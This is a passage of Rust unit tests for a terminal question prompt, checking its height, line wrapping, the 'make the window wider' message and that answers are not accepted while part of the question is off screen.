    // Three lines of text and a blank one, three rows, a blank line and the footer.
    assert_eq!(asking.height(80), 9);
    assert!(asking.fits(80, 9));
    let drawn: Vec<String> = asking.lines(true).iter().map(Line::to_string).collect();
    assert_eq!(
        drawn,
        [
            "Heading",
            "",
            "  /a/path",
            "",
            "❯ 1. First",
            "  2. Second",
            "  3. Third",
            "",
            "Footer"
        ]
    );
    assert_eq!(asking.kept(), 4);
    // A question with no text starts at its rows.
    let bare = Asking::new(question(Some(0)), Instant::now());
    assert_eq!(bare.height(80), 5);
    assert_eq!(bare.kept(), 0);
}

#[test]
fn no_answer_is_taken_while_any_of_the_text_is_off_screen() {
    let now = Instant::now();
    let mut asking = Asking::new(with_intro(&["Heading", "", "  /a/path"]), now);
    // The rows and the footer alone would fit in five lines. The question does not.
    for rows in 5..9 {
        assert!(!asking.fits(80, rows), "{rows}");
    }
    let fits = asking.fits(80, 8);
    assert_eq!(asking.lines(fits), [Line::from(TALLER)]);
    assert_eq!(asking.kept(), 0);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Wait);
    assert_eq!(press(&mut asking, Down, now + ms(1200)), Wait);
    // Grown by one row, it is whole, and it gets its own quiet second.
    let fits = asking.fits(80, 9);
    assert!(fits);
    asking.lines(fits);
    asking.settle(now + ms(2000));
    assert_eq!(press(&mut asking, Enter, now + ms(2999)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(3999)), Done(Chosen(0)));
}

#[test]
fn text_above_the_rows_wraps_with_its_indent_and_every_line_counts() {
    let path = format!("  /{}", "p".repeat(60));
    let sentence = ["word"; 12].join(" ");
    let asking = Asking::new(with_intro(&["Heading", &path, &sentence]), Instant::now());
    assert_eq!(asking.height(80), 9);
    // At 40 columns the path takes two lines and the sentence two.
    assert_eq!(asking.height(40), 11);
    assert!(!asking.fits(40, 10));
    assert!(asking.fits(40, 11));
    let drawn: Vec<String> = asking.lines(true).iter().map(Line::to_string).collect();
    assert!(drawn.iter().all(|line| line.width() <= 40));
    assert_eq!(drawn[1], format!("  /{}", "p".repeat(37)));
    assert_eq!(drawn[2], format!("  {}", "p".repeat(23)));
    assert_eq!(drawn[3], ["word"; 8].join(" "));
    assert_eq!(drawn[4], ["word"; 4].join(" "));
    assert_eq!(drawn[5], "");
    assert_eq!(asking.kept(), 6);
}

#[test]
fn the_words_that_ask_for_a_wider_window_wrap_in_a_window_narrower_than_they_are() {
    let asking = Asking::new(with_intro(&["Heading"]), Instant::now());
    assert_eq!(asking.wanted(39), 1);
    assert_eq!(asking.wanted(30), 2);
    let fits = asking.fits(30, 5);
    assert!(!fits);
    assert_eq!(
        asking.lines(fits),
        [
            Line::from("Make the window wider to"),
            Line::from("answer.")
        ]
    );
    let fits = asking.fits(10, 5);
    let drawn = asking.lines(fits);
    assert!(drawn.iter().all(|line| line.width() <= 10));
    assert_eq!(drawn.len(), usize::from(asking.wanted(10)));
    // From `NARROW` columns up the reader wants the question's own height.
    assert_eq!(asking.wanted(40), asking.height(40));
}
